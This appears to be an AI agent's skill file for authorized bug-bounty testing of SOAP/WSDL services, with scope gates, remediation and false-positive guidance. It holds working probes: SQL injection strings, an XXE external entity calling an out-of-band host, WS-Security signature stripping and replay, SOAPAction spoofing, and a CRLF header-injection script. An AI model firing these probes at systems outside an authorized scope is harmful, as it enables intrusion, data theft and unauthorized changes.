---
name: soap
category: vulnerabilities
aliases: ["soap", "wsdl", "ws-security"]
description: "Executable SOAP and WSDL procedure: inventory the contract and operations, then test operation and object authorization, SOAPAction routing, WS-Security validation and replay, parameter movement, the fault channel, parser edges and gateway trust, with exact curl and python3 probes per test, a decision tree, validation, false positives, chain-to-impact, evidence bar, platform execution path and corpus basis."
depends_on: [xxe, ssrf, crlf-injection, api-security]
---

# SOAP and WSDL security

SOAP is XML with an envelope, a header and a body. It survives in enterprise integrations, payment
gateways, identity providers and government systems. The bugs are ordinary: an exposed WSDL, an
operation with no authorization, a parameter that reaches a sink, a signature present but never
validated, a parser that expands entities. XML makes them slower to test, not different.

Deliverable: the contract and operation inventory; an authorization matrix over anonymous, account
A, account B and an admin-shaped call; the envelope, headers and SOAPAction per probe; the control
call; the response proving the boundary crossed; the named missing check.

## Ownership and boundaries

| Neighbor skill | Owns | Used here for |
|---|---|---|
| `xxe` | DOCTYPE, entities, parameter entities, XInclude, schema-location fetch, XSLT `document()`, protocol handlers, OOB exfiltration | T7's parser probe; depth, file targets and exfiltration belong to `xxe` |
| `ssrf` | URL resolution, allowlist bypass, redirect and DNS rebinding, metadata escalation | the fetch behind an operation URL parameter or XXE-as-SSRF (T7, T8) |
| `crlf-injection` | CR and LF at a line sink, encoding ladder, response splitting, cache confirmation | the SOAPAction and SOAP 1.2 `action` value reaching a header or redirect (T10) |
| `api-security` | OWASP API Top 10, BOLA and BFLA, mass assignment, inventory | T2 and T4 vocabulary when SOAP is one API surface |
| `saml-security` | signed assertion structure, signature wrapping, canonicalization, replay | the WS-Security signed-assertion cases in T6 |
| `sql-injection`, `xpath-injection`, `ldap-injection` | payload families for the syntax a parameter reaches | T5 proves the parameter moves into a sink, then hands extraction over |
| `broken-function-level-authorization` | function-level authorization class and enumeration | T2's admin-operation claim |
| `http-request-smuggling`, `host-header-injection`, `log-injection` | framing, trusted header names, log structure | a SOAPAction or header finding whose damage lands there |

Three trust boundaries sit between the client and the operation: transport, message auth
(WS-Security or a bearer header) and operation authz (the caller and the object); the edge
checking a token does not mean the backend did.

One root cause, one finding: one missing operation check is one finding even when several operations
share it; the same operation through a second gateway path is the same finding; a parser feature and
an authorization gap are separate findings.

## Scope gate

1. Scope: `program_intel` with `action="scope"`, `platform` and `handle` confirms the host is in
   scope; `action="detail"` gives the summary. It returns no policy text, so rules on partner
   testing, financial operations and parser payloads are read from the program page first.
2. Identity: two researcher-owned accounts through `obsidra_test_account` (`action="plan"` before
   `action="register"`; at most 2 per call, 8 per target, 60 s cooldown), because object
   authorization needs an owner and a non-owner. An anonymous service needs one owned object.
3. Payload safety: no entity-expansion bomb, no file read you are not allowed to use; prefer a benign
   entity resolving to an owned host. `xxe` owns the safety matrix; T7 keeps the first probe
   reversible.
4. Volume and state: six requests per hypothesis, four concurrent at most, no operation brute force
   beyond the contract list, stop at the first proof; record every call and fault, mask identifiers,
   restore what you created, never read beyond the object you own.

## Discovery signals

| Signal | Where to find it | Why it is vulnerable |
|---|---|---|
| `content-type: text/xml` or `application/soap+xml` | Recorded traffic | The XML parser is reachable from the edge |
| `?wsdl`, `?singleWsdl`, `.asmx?wsdl`, `?wsdl2` | Direct request, client source | The contract names operations and endpoints |
| `SOAPAction`, `soap:Envelope`, `wsse:Security` | Request capture | Operation routing and message auth are visible |
| `soap:Fault`, `faultstring`, `faultcode` | Error response | Debug channel separating schema from code |
| Partner, ERP, identity or payment integration | Program scope, artifacts | SOAP survives where integration contracts are old |
| Operation names in a bundle, APK or docs | `traffic_search`, `js_pipeline` | Shape is known when the WSDL is disabled |
| A gateway in front and a backend host in recon | `recon_run`, traffic | The edge may be the only authenticated hop |
| Admin or financial operation in the contract | WSDL parse | Highest-value operation to test first as a user |
| A second contract version or an older `.asmx` route | Retired endpoints, archives | The older service keeps the older rule set |
| MTOM or attachment parts in a response | `multipart/related` | An attachment URI is a file or URL parser |

## Attack surface

Endpoints: the service path (`/Service.asmx`, `/services/OrderService`, `/ws/User`,
`/axis2/services`, `/Service.svc`), contract paths (`?wsdl`, `?singleWsdl`, `?WSDL`, `?wsdl2`), admin
paths (`/axis2-admin/`, `/admin`, `/mex`), versioned twins (`/v1/`, `/v2/`, `/old/`), and the
internal host the gateway forwards to. Envelope fields: `Header` (WS-Security, routing, transaction,
correlation, tenant), `Body` operation and parameters, object identifiers (`userId`, `accountId`,
`orderId`, `tenantId`, `id`), type attributes, nillable elements, attachment references. Headers:
`SOAPAction`, `Content-Type` (`text/xml` for 1.1, `application/soap+xml` with an `action` parameter
for 1.2), `Host`, gateway forwarding headers, and any `X-` framework header a middleware treats as
internal. Surfaces: web, mobile or desktop client, partner integration, batch or import job, admin
console, management API, and the retired service that still answers.

## Mechanism table

| Mechanism | The assumption that breaks | Signal | Test |
|---|---|---|---|
| Published WSDL | The contract is public only for public operations | Admin or internal operations listed | T1 |
| No operation authentication | Every operation requires a token | Anonymous call returns data or mutates state | T2 |
| No operation authorization | Authentication implies authorization | A user token calls an admin-named operation | T2 |
| Object authorization | A valid caller reads only their object | `userId` swap returns another principal's object | T4 |
| SOAPAction routing | The header selects a service but the body is authorized | Header and body name different operations; one is reached | T3 |
| WS-Security presence | A `wsse:Security` header means signed | Header removed or signature stripped and the call succeeds | T6 |
| WS-Security replay | A signature is bound to time and nonce | A captured signed request is accepted again | T6 |
| Signed-subset wrapping | Signature valid implies the read element was signed | A signed sibling is read for the unsigned element | T6 |
| Parameter reaches a sink | Operation parameters are typed and bound | Quote or type change alters fault or result | T5 |
| Fault verbosity | Production faults are generic | Stack, SQL, path or class in `faultstring` or `detail` | T2 |
| DTD and external entities | The schema validator blocks entities | Entity resolves in the body or a stored field | T7 |
| Gateway validation | The edge validates what the backend will use | Direct backend path or framework header skips the edge | T8 |
| XSD is enforced | Unknown and duplicate elements are rejected | Extra element sets a property; last element wins | T9 |
| Retired service version | One service enforces one policy | The old `.asmx` route has no auth or no authz | T1 |
| Header is not a line sink | Header values cannot produce a second line | CRLF in SOAPAction splits a response header | T10 |

## Decision tree

```
You have an XML request the server answers.
- Contract? GET ?wsdl, ?singleWsdl, .asmx?wsdl, /axis2/services, ?wsdl2; follow wsdl:import
  and xsd:import -> T1. No contract -> shape from client artifact, docs, fault names.
- List operations; flag admin, financial, import, export, delete, transfer, approve.
- Auth matrix: anonymous, A, B, admin-shaped -> T2. Anonymous succeeds on a critical function ->
  report and stop. Rejected -> gateway or operation? -> T2/T8.
- Object id inside the operation: swap to B's owned object -> T4; read it back.
- SOAPAction differs from the body, empty, or another namespace -> T3.
- Signed or token header: remove, strip signature, replay, swap token, move timestamp -> T6.
- Parameter typed, quoted or concatenated: control, quote, boolean, time -> T5.
- DOCTYPE, entity or attachment surface: benign entity, then OOB, then file -> T7.
- Gateway fronts the service: alternate path, direct backend, framework header -> T8.
- Otherwise the binder: extra element, duplicate, namespace, type -> T9.
- Header value with CRLF or reflected into a header -> T10.
- Older route, version path or second contract answers -> T1.
- Impact: which object, whose data, which operation, how repeatable -> chain table.
```

## Test 1: Contract inventory, operation map and retired services

Fetch every contract path, follow imports, diff operation sets. The WSDL gives operations, messages,
bindings and endpoints; the XSD gives types and rules; a leaked XSD is often enough to build a
request when the WSDL is hidden. Old contracts keep old rules, so include versioned paths, deployment
files and the older surface in the sweep.

```bash
BASE='https://target.tld/Service.asmx'
for p in '?wsdl' '?singleWsdl' '?WSDL' '?wsdl2' '' ; do
  f="/tmp/soap-wsdl-$(printf '%s' "$p" | tr -c 'a-z0-9' '_').xml"
  echo "$p $(curl -sS -o "$f" -w '%{http_code} %{size_download}' "${BASE}${p}") ops=$(grep -c 'wsdl:operation' "$f")"
done
for p in '/v1' '/v2' '/old' '/Service.asmx.bak' '/services/OrderService'; do
  echo "$p $(curl -sS -o /dev/null -m 10 -w '%{http_code} %{size_download}' "https://target.tld${p}?wsdl")"
done
```

Read every name: `GetUser`, `ListUsers`, `UpdateUser`, `DeleteUser`, `AdminDeleteUser`,
`ExportUsers`, `Transfer`, `Refund`, `Approve`, `Import`, `SetStatus`; an admin or financial
operation is the priority, tested as a user first. Follow `wsdl:import` and `xsd:import`; an internal
hostname in an endpoint address is a leak and a T8 target. With two surfaces answering, the weaker
one is the finding; a deployment file alone is information disclosure until an operation on it does
something.

## Test 2: Operation authorization matrix and the fault channel

Capture the control first: the canonical operation with the token the UI uses, then the same envelope
anonymously and with a user token, and an admin-named operation. A `soap:Client` or `env:Sender`
fault means the body reached schema validation; a `soap:Server` or `env:Receiver` fault means it
reached code, which decides whether a parameter is injectable or merely malformed. The fault is also
a leak channel: a stack, a query, a path or a class in `detail` is a disclosure, while a generic
fault is the production control.

```python
#!/usr/bin/env python3
# Usage: python3 soap_authz.py https://target.tld/Service.asmx urn:example GetUser AdminDeleteUser
import sys, urllib.request, urllib.error
URL, NS, OPS = sys.argv[1], sys.argv[2], sys.argv[3:]
for who, tok in {"anon": None, "userA": "<token-A>", "userB": "<token-B>"}.items():
    for op in OPS:
        body = ('<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                f'<soap:Body><{op} xmlns="{NS}"><userId>1</userId></{op}></soap:Body></soap:Envelope>').encode()
        h = {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}/{op}"'}
        if tok:
            h["Authorization"] = "Bearer " + tok
        try:
            with urllib.request.urlopen(urllib.request.Request(URL, data=body, headers=h, method="POST"), timeout=20) as r:
                st, resp = r.status, r.read(3000).decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            st, resp = e.code, e.read(3000).decode("utf-8", "replace")
        print(op, who, st, 'Fault' not in resp and st < 400, resp[:80])
```

The finding is an operation returning another principal's data, mutating state, or performing an
admin action with a user or anonymous token; a reject proves a check exists, so confirm it is not
the gateway answering (T8). For the leak channel, repeat with a bad type, missing element, bad enum
and foreign namespace, keeping a valid call as the control.

## Test 3: SOAPAction and action routing

SOAP 1.1 routes on `SOAPAction`; SOAP 1.2 puts the action in the Content-Type `action` parameter. A
gateway may accept one and not the other, and the router and the operation may read different parts
of the message.

```bash
for act in '"urn:example/GetUser"' '"urn:example/AdminDeleteUser"' '""' 'urn:example/GetUser' '"urn:other/GetUser"'; do
  curl -sS -o /tmp/act.out -w "action=${act} status=%{http_code} bytes=%{size_download}\n" \
    -X POST 'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' \
    -H "SOAPAction: ${act}" --data-binary @/tmp/soap-getuser.xml
done
curl -sS -o /tmp/act12.out -w 'soap12=%{http_code}\n' -X POST 'https://target.tld/Service.svc' \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:example/AdminDeleteUser"' \
  --data-binary @/tmp/soap-getuser.xml
```

Then send header and body out of step in both directions. If the action changes the backend while the
body keeps its operation, routing and authorization are on different documents; a mismatch with no
state change is a routing bug, not an authorization bypass.

## Test 4: Object and property authorization inside an operation

SOAP operations carry object identifiers like REST routes. Use two owned identities and one owned
object each; swap the identifier in the body, then read the object in a second call rather than
trusting the write response.

```bash
for pair in 'alice:<token-A>:<object-A>' 'bob:<token-B>:<object-A>'; do
  who=${pair%%:*}; rest=${pair#*:}; tok=${rest%%:*}; oid=${rest##*:}
  printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetAccount xmlns="urn:example"><accountId>%s</accountId></GetAccount></soap:Body></soap:Envelope>' "$oid" > /tmp/obj.xml
  echo "$who $(curl -sS -o /tmp/obj-$who.xml -w '%{http_code} %{size_download}' -X POST \
    'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:example/GetAccount"' -H "Authorization: Bearer ${tok}" --data-binary @/tmp/obj.xml)"
done
grep -l '<Fault' /tmp/obj-*.xml || echo 'no fault in either response'
```

Sweep the identifier space: own id, sibling id, out-of-range, numeric shift, string form, an array of
ids in one element. A read returning the sibling object is the finding; a write that persists on it
is stronger. An update accepting fields the form never sends (`role`, `tenantId`, `ownerId`,
`status`, `approved`) is mass assignment at the SOAP layer, owned by `api-security`.

## Test 5: Parameter movement and injection handoff

The typed XML element is still a string at the sink. Prove the parameter moves into a query by
sending a control, a quote, a boolean pair and a time pair, and reading whether the fault or result
changes with the payload. Extraction families belong to `sql-injection`, `xpath-injection` and
`ldap-injection`; this test proves the SOAP transport carries them.

```bash
for v in '1' "1'" "1' OR '1'='1" '1 OR 1=1' "1' AND '1'='2" '1]]><x/>' ; do
  printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetUser xmlns="urn:example"><userId>%s</userId></GetUser></soap:Body></soap:Envelope>' "$v" > /tmp/inj.xml
  echo "value=${v} $(curl -sS -o /tmp/inj.out -w '%{http_code} %{size_download}' -X POST \
    'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:example/GetUser"' -H 'Authorization: Bearer <token-A>' --data-binary @/tmp/inj.xml)"
  grep -o 'faultstring>[^<]*' /tmp/inj.out | head -1
done
```

A sink is proven when the response changes with the payload and not with the control, or when the
time separates by more than the sampled spread (five samples, median). A fault saying the value is
invalid proves validation, not that a query ran; hand extraction to the owning skill.

## Test 6: WS-Security validation, replay and token swap

A valid signature does not mean the caller may read another tenant, and a signature that is present
does not mean it was checked. Capture one signed request, then remove, strip, replay and swap.

```bash
python3 - <<'PY'
import re
src = open('/tmp/wsse-captured.xml', errors='replace').read()
open('/tmp/wsse-nosec.xml', 'w').write(re.sub(r'<wsse:Security[\s\S]*?</wsse:Security>', '', src))
open('/tmp/wsse-nosig.xml', 'w').write(re.sub(r'<ds:Signature[\s\S]*?</ds:Signature>', '', src))
PY
for f in /tmp/wsse-captured.xml /tmp/wsse-nosig.xml /tmp/wsse-nosec.xml; do
  echo "${f##*/} $(curl -sS -o /tmp/wsse.out -w '%{http_code} %{size_download}' -X POST 'https://target.tld/Service.asmx' \
    -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:example/Transfer"' --data-binary @"$f")"
done
```

Replay the exact signed bytes twice, then shift the `wsu:Timestamp` `Created` and `Expires` by -3600,
-60, 0, 60, 3600 and 86400 seconds, one variable per call: a small inside-window shift is the control,
a 3600 second shift accepted is the finding. Swap the principal next: `BinarySecurityToken`,
`UsernameToken` username, SAML `NameID`, or the `wsu:Id` the signature `Reference URI` points at. A
signature over the response but not the assertion, or over a sibling element the service does not
read, is signature wrapping; `saml-security` owns the fix. A signature with no `wsu:Timestamp`, no
`Nonce`, or an acceptance window that never closes is replayable.

## Test 7: Parser edges at the SOAP boundary (XXE handoff)

The parser is reachable through every XML body, including an attachment, a stored field re-parsed
later, and an XMLData section the contract exposes as a string. Keep the first probe benign and
reversible, use an owned or OOB host before a local file, and hand depth to `xxe`.

```bash
# Benign internal entity first, then an external entity to the OOB URL from oob_create.
printf '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY marker "obsidra-probe">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetUser xmlns="urn:example"><userId>&marker;</userId></GetUser></soap:Body></soap:Envelope>' > /tmp/xxe.xml
curl -sS -X POST 'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:example/GetUser"' -H 'Authorization: Bearer <token-A>' --data-binary @/tmp/xxe.xml | head -c 800
printf '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://<oob-url>/soap">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetUser xmlns="urn:example"><userId>&xxe;</userId></GetUser></soap:Body></soap:Envelope>' > /tmp/xxe-oob.xml
curl -sS -o /tmp/xxe-oob.out -w 'oob=%{http_code}\n' -X POST 'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:example/GetUser"' --data-binary @/tmp/xxe-oob.xml
```

Then probe the matrix at one field: external DTD with a parameter entity, XInclude, schema-location
fetch, and an MTOM attachment whose URI is a `file://` or internal URL. A gateway may block DOCTYPE
while a stored field or worker parses the same bytes later; a parser error from a DOCTYPE is not
proof of file read. Confirm with `oob_hits` before claiming a blind hit; file targets and
exfiltration belong to `xxe`.

## Test 8: Edge trust, backend reach and routing shadows

The gateway terminates TLS and validates a token; the backend trusts the edge. Test what the backend
does when the edge is skipped or a framework header is set, and whether the protected rule is the
only route to the backend.

```python
#!/usr/bin/env python3
# Usage: python3 soap_edge.py https://target.tld /tmp/soap-getuser.xml
import sys, urllib.request, urllib.error
ORIGIN, BODY_PATH = sys.argv[1], sys.argv[2]
BODY = open(BODY_PATH, "rb").read()
for label, path in [("edge", "/Service.asmx"), ("version", "/v1/Service.asmx"), ("admin", "/admin/Service.asmx"), ("old", "/Service.asmx.bak")]:
    req = urllib.request.Request(ORIGIN + path, data=BODY, method="POST",
        headers={"Content-Type": "text/xml; charset=utf-8", "SOAPAction": '"urn:example/GetUser"'})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            print(label, r.status, len(r.read(2000)))
    except urllib.error.HTTPError as e:
        print(label, e.code, e.read(160))
```

Also test the direct backend from recon (owned evidence only, never a guessed host), a second
listener, and a framework header a middleware treats as internal (for example
`x-middleware-subrequest` where recon proves the stack). A gateway reject is not a backend
authorization result: keep the fault body and decide which hop produced it.

## Test 9: Schema, type and namespace gaps

XSD validation is often advisory. Send an element the schema does not define, a duplicate, a scalar
where an object is expected, a foreign-namespace element with the same local name, and an array
wrapper. The question is which parser sees which value.

```bash
curl -sS -X POST 'https://target.tld/Service.asmx' -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:example/UpdateUser"' -H 'Authorization: Bearer <token-A>' --data-binary @- <<'XML'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><UpdateUser xmlns="urn:example">
<userId>1</userId><role>ADMIN</role><tenantId>other-tenant</tenantId><userId>2</userId><x:userId xmlns:x="urn:other">3</x:userId>
</UpdateUser></soap:Body></soap:Envelope>
XML
```

Read the object back after every accepted binder probe: an accepted request with no persisted change
is a control, not a finding. A setter for a server-owned field is mass assignment; a duplicate where
one parser keeps the first and another keeps the last is a differential worth a chain. Other probes:
a scalar for an object (`<profile>text</profile>`), an array wrapper with repeated `<item>`, an
`xsi:type` change, and a SOAP-encoded array with `soapenc:arrayType`; never rely on the declared type
as a constraint.

## Test 10: Header sinks at the SOAP transport (CRLF handoff)

`SOAPAction` is a header value and the SOAP 1.2 `action` is a Content-Type parameter. If either is
reflected into a response header, a redirect, a log line or a cached header set, the newline is the
finding. This is the `crlf-injection` class; keep the raw wire artifact here and hand the encoding
ladder and cache confirmation there.

```python
#!/usr/bin/env python3
# Usage: python3 soap_crlf.py target.tld 443 /Service.asmx
import socket, ssl, sys
HOST, PORT, PATH = sys.argv[1], int(sys.argv[2]), sys.argv[3]
BODY = b'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body/></soap:Envelope>'
CASES = [("action", b'Content-Type: text/xml; charset=utf-8', b'SOAPAction: "urn:x\r\nX-Obsidra: 1"'),
         ("encoded", b'Content-Type: text/xml; charset=utf-8', b'SOAPAction: "urn:x%0d%0aX-Obsidra: 1"'),
         ("soap12", b'Content-Type: application/soap+xml; action="urn:x\r\nX-Obsidra: 1"', b'')]
for label, ctype, hdr in CASES:
    raw = (b'POST ' + PATH.encode() + b' HTTP/1.1\r\nHost: ' + HOST.encode() + b'\r\n' + ctype + b'\r\n'
           + hdr + (b'\r\n' if hdr else b'') + b'Content-Length: ' + str(len(BODY)).encode() + b'\r\nConnection: close\r\n\r\n' + BODY)
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        with ssl.create_default_context().wrap_socket(s, server_hostname=HOST) as t:
            t.sendall(raw)
            data = t.recv(4096).decode("utf-8", "replace")
    print(label, repr(data.splitlines()[0] if data else ''), 'X-Obsidra' in data.split("\r\n\r\n")[0])
```

Only report the newline when it reaches a second line in the response or a downstream consumer that
matters; a header value echoed inside a JSON error is not header injection. Evidence is the raw
response bytes with the extra header or the split status line, plus the control without the CRLF.

## Stack matrix

| Stack | Contract shape | Practical difference |
|---|---|---|
| Apache Axis2 | `/axis2/services`, `?wsdl`, `?wsdl2` | Admin services may be on a separate path; SOAP 1.2 WSDL can list more bindings |
| .NET WCF / ASMX | `?wsdl`, `?singleWsdl`, `.svc?wsdl`, mex | Faults often include stack and configuration detail; `singleWsdl` inlines imports |
| Java JAX-WS, Spring-WS | `?wsdl`, WS-Policy, contract-first | Policy assertions may be advertised and not enforced; Spring-WS routes by SOAPAction |
| WebSphere, SAP PI, MuleSoft, Apigee | gateway or middleware | Proxies rewrite headers, terminate auth and trust the backend, and map operations to internal services |

## Validation

1. Contract inventory: URL, status, byte size and operation list per contract, including versioned
   and retired surfaces; followed imports; endpoint addresses.
2. Authorization matrix: anonymous, A, B and admin-shaped calls with status, fault code and body
   excerpt, for every priority operation.
3. Exact envelope, headers and SOAPAction per probe, and the control differing by one variable.
4. Boundary-crossed proof: another principal's data read in a second call, an admin operation with a
   durable state change, a sink oracle separating payload from control, an accepted replay, or a
   validated OOB interaction plus the file or internal response.
5. Server read after the series; gateway/backend attribution; the named missing check; a fresh
   session or second surface that reproduces it; the restore statement.

## False positives

- A public WSDL for a public service is the contract, not a finding; a contract listing internal
  admin operations is.
- A gateway reject is not a backend authorization result; test the backend path or another route.
- A generic `Internal Server Error` with no sink text is not injection.
- A signature present but rejected is the control working; a malformed signature accepted is the
  finding.
- A parser error from a DOCTYPE can mean entities were blocked; the finding needs the resolved value
  or a callback.
- An operation in the WSDL that faults for every caller is unreachable, not unauthorized.
- A 200 with no state change after a mass-assignment probe is a field check; the finding is the field
  that persists.
- A SOAPAction mismatch that only changes a log line or routing error is a routing defect; keep it
  only when another operation or security context is reached.
- A reflected fault containing the payload is reflection; the sink signal is a semantic change that
  follows the payload and not the control.
- A verbose fault in development behind a hostname gate, or an alternate backend path returning the
  same gateway error, is not production disclosure or a bypass.
- A replay accepted after the window the vendor documents is documented behaviour; cite the window.

## Chain to impact

| Chain | Steps | Impact shape |
|---|---|---|
| WSDL to unauthenticated admin operation | Parse contract, call the mutating operation anonymously, read the object back | Critical when it deletes, transfers or approves |
| SOAPAction spoof to admin operation | Reach the routed backend with a user token, show the operation executed | High when state changes; routing only otherwise |
| Operation authz to cross-tenant read | Account B calls with account A's object id | High; the boundary is the impact |
| Object authz to write or transfer | Swap the id on update or transfer, read both objects | Critical when value moves |
| Parameter injection to extraction | Prove the sink, hand extraction to `sql-injection` or `xpath-injection` | High with extracted data |
| WS-Security replay or wrapping | Replay a captured transfer, or move the signed element and read the unsigned assertion | Critical when the replay or forgery mutates |
| XXE or MTOM to file read | Prove the entity or attachment fetch, read a credential file, use it only where authorized | Critical; keep the second use authorized and separate |
| Edge bypass, fault leak or retired surface | Reach the backend directly or with a framework header; use the leaked query or the older surface | High with an internal response or a weaker rule set |

## Evidence bar

- Contract: URL, status, byte size, operation list, imported targets, endpoint addresses.
- Envelope and headers: full XML, `Content-Type` with the SOAP version, `SOAPAction` or the 1.2
  `action`, and the auth material used (masked).
- Control call: the same request with the caller's own object or a valid token, in the series.
- Boundary-crossed response: another principal's data, the admin operation's durable effect, the sink
  oracle pair, the accepted replay with its timestamp, or the OOB interaction plus outcome.
- Service version and stack fingerprint, with the server read-back after the series; replay window
  for WS-Security, measured or quoted; gateway attribution with the control on the other hop;
  restore statement; named missing check and fix surface.

Rejected: a WSDL alone; an operation name alone; a 200 on an admin operation with no state change; a
fault with the payload echoed but no semantic difference; a signature removed but the call rejected
by the gateway; an OOB hit with no reachable outcome; a generic 500; a test-account object read as
"another tenant"; two surfaces sharing one root cause reported twice.

## Platform execution path

1. `chain-building` with the class matching the primitive: `vulnclass="bfla"` or `"auth-bypass"`
   for operation authorization, `"idor"` for the object inside an operation, `"xxe"` for the parser
   edge, `"crlf-injection"` for the header sink; load the skill it points to.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the SOAP host is in
   scope; `action="detail"` for the summary. It returns no policy text, so rules on partner testing,
   financial operations and parser payloads are read from the program page first.
3. `obsidra_test_account` with `action="plan"` and `host` before registration; `action="register"`
   with `max_accounts=2`; `action="list"` for ids; `action="reveal"` with `reveal=true` only when a
   login needs the credential; `action="delete"` at engagement end.
4. `traffic_search` with `host`, `contains` for paths (`asmx`, `svc`, `wsdl`, `/ws/`, `services`) and
   `body_contains` for markers (`soap:Envelope`, `SOAPAction`, `wsse`, an operation or field name),
   `limit` at most 10 and `page` to continue; `traffic_get` with the row `id`; `traffic_blob` with
   the `hash` when a WSDL or XML body was truncated. Reuse the captured envelope.
5. `oob_create` with a `purpose` naming the sink and a short `ttl_minutes` for every blind parser,
   SSRF or attachment probe; read `configured` first, embed `url` or `token.host_hint`, then
   `oob_hits` with `token`, `after_id` and `wait_seconds` (120 is the cap) until the hit arrives or
   the budget is spent. No hit means unproven.
6. `record_fact` once per verdict: `summary` the conclusion, `detail` the operation, envelope
   variant, status and fault code, `evidence` the one line with the observed response or hit,
   `confidence` `observed` or `inferred`, `facts[]` for a batch; a negative result is a fact too.
7. `report_finding` with `vulnclass` (`bfla`, `auth-bypass`, `idor`, `xxe`, `crlf-injection`,
   `info-disclosure` as the primitive dictates), a `name` that is a title within 96 characters,
   `severity`, `summary`, `evidence`, `description` (root cause), `impact` (whose data, which
   operation, which state), `remediation`, `asset_ids`, `intent_id` and `traffic_refs` with roles
   `baseline`, `proof`, `verification`, `supporting`.
8. `bind_finding_traffic` with the standalone `finding_id` from `report_finding` and verified
   `traffic_refs`; then `get_finding_traffic` and `update_finding_report` with the version read;
   `list_findings` first to attach to the existing record instead of duplicating it.
   `honeypot_check` before a blind parser hunt; `add_task_hint` to hand a chain step to another task;
   `prove_goal` or `goal_met` only when a boundary is actually reached.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-005` | External entities are valid XML functionality with three escalation modes: in-band file read, OOB through an attacker-hosted DTD with nested parameter entities, and XXE-as-SSRF port mapping from response timing; one discovered surface was a SOAP `.asmx` XMLData section. T7 keeps the benign first probe. |
| `synack-020` | A filter at one parse site does not protect a second: DOCTYPE was blocked at the SOAP entry, but an HTML-encoded XML field was stored and re-parsed on retrieval by an unhardened parser. T7's stored variants, T1's older surface. |
| `given-019` | An unauthenticated SOAP management API accepted an attacker URL, dialled it, and passed the attacker certificate's Common Name into a shell context, so the validator's rejection was the execution signal. T8 plus T2. |
| `vendor-032` | A framework header intended as internal skipped the only authorization layer and reached an admin-only XML parser, yielding XXE and local file read. T8 and T7. |
| `vendor-012` | XML signature validation rests on canonicalization of a signed subtree, and an enveloped signature lets a signed element move while the verifier reads an unsigned one. T6's signed-subset wrapping. |
| `synack-009` | Authorization enforced at a different layer than the attacker talks to: a hidden field editable through a proxy, a base path checked but sub-paths not, a response not scoped to the caller. T2 and T4. |
| `synack-036` | Field-level authorization can exist while the target selector is only IDOR-weak, and the binder accepts fields the form never sends. T4 and T9. |
| `given-004` | A validator must handle a value before deciding, so a rejection can still be a side effect of handling it. T2's fault channel, T7's rejected-DOCTYPE rule. |
| `given-001` | Deprecation is documentation, reachability is routing; the old endpoint keeps answering the old way. T1. |

No public program report with a verifiable id was available when this file was first written; the
probes and proof patterns are practitioner experience plus the corpus records above.

## Detection and remediation

Detection: a `.wsdl` or `?singleWsdl` request from an external client; a SOAPAction that does not
match the body; a fault with a stack or query; a WS-Security header without a signature; a replayed
signed message; a request to an admin-named operation; a SOAP path that skips the gateway; an XML
body with a DOCTYPE, entity declaration or attachment URI pointing at a file or host.

Remediation: authenticate and authorize every operation at the service, not only at the gateway;
bind the operation to the body and reject a mismatched SOAPAction; validate the signature over the
element the service reads, with a nonce and a closed timestamp window; disable WSDL in production or
require auth; parameterize SQL and XPath and validate XML against a strict schema rejecting unknown
elements; disable DTDs and external entity resolution on every parser that touches SOAP, including
stored fields, importers and attachments; make faults generic in production; add a test that calls
every admin operation with a non-admin token.

```java
// Disable DTDs and external entities on the parser that reads the SOAP body.
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```

## Failure modes and when not to use

- The gateway authenticates and the backend trusts the edge; a direct backend call may bypass both,
  but you need evidence of the backend host before testing it.
- WS-Security is enforced with a valid signature and a nonce window; replay and tampering need a
  client certificate or key you do not have.
- SOAP 1.2 only: `SOAPAction` is ignored, so test the Content-Type `action` parameter.
- WSDL disabled: guess shapes from the client artifact, documented examples or fault names; a 500
  with a different fault is the oracle. Gateways throttle and may ban the source, so keep the probe
  count low and stop at one proof.
- The parser is hardened (DTDs and external entities disabled), so XXE is not reachable there; say
  so instead of escalating. Entity expansion limits reject large or nested entities, and that error
  is not proof of file read.
- The program excludes partner or enterprise integration testing, or the service belongs to a third
  party; do not touch it, even when the contract is public.
- The endpoint is REST/JSON with no XML envelope, or the WSDL describes intentionally public
  operations only; the finding is the boundary crossed, not the contract itself.

## Pro tips

1. A WSDL is a map; the callable admin operation is the finding.
2. A SOAPAction mismatch is a routing bug; the body may still be authorized. Prove which service
   answered before calling it an authorization bypass.
3. A signature that covers the response but not the assertion is a wrapping bug; find the reference
   URI the verifier resolves, not the one the document shows.
4. A fault with a stack is a disclosure; a generic fault is the control. Keep one of each.
5. A DTD in a SOAP body is XXE, not SOAP injection; keep the parser proof in T7.
6. An MTOM/XOP attachment URI is a file or URL parser; test one attachment reference per call.
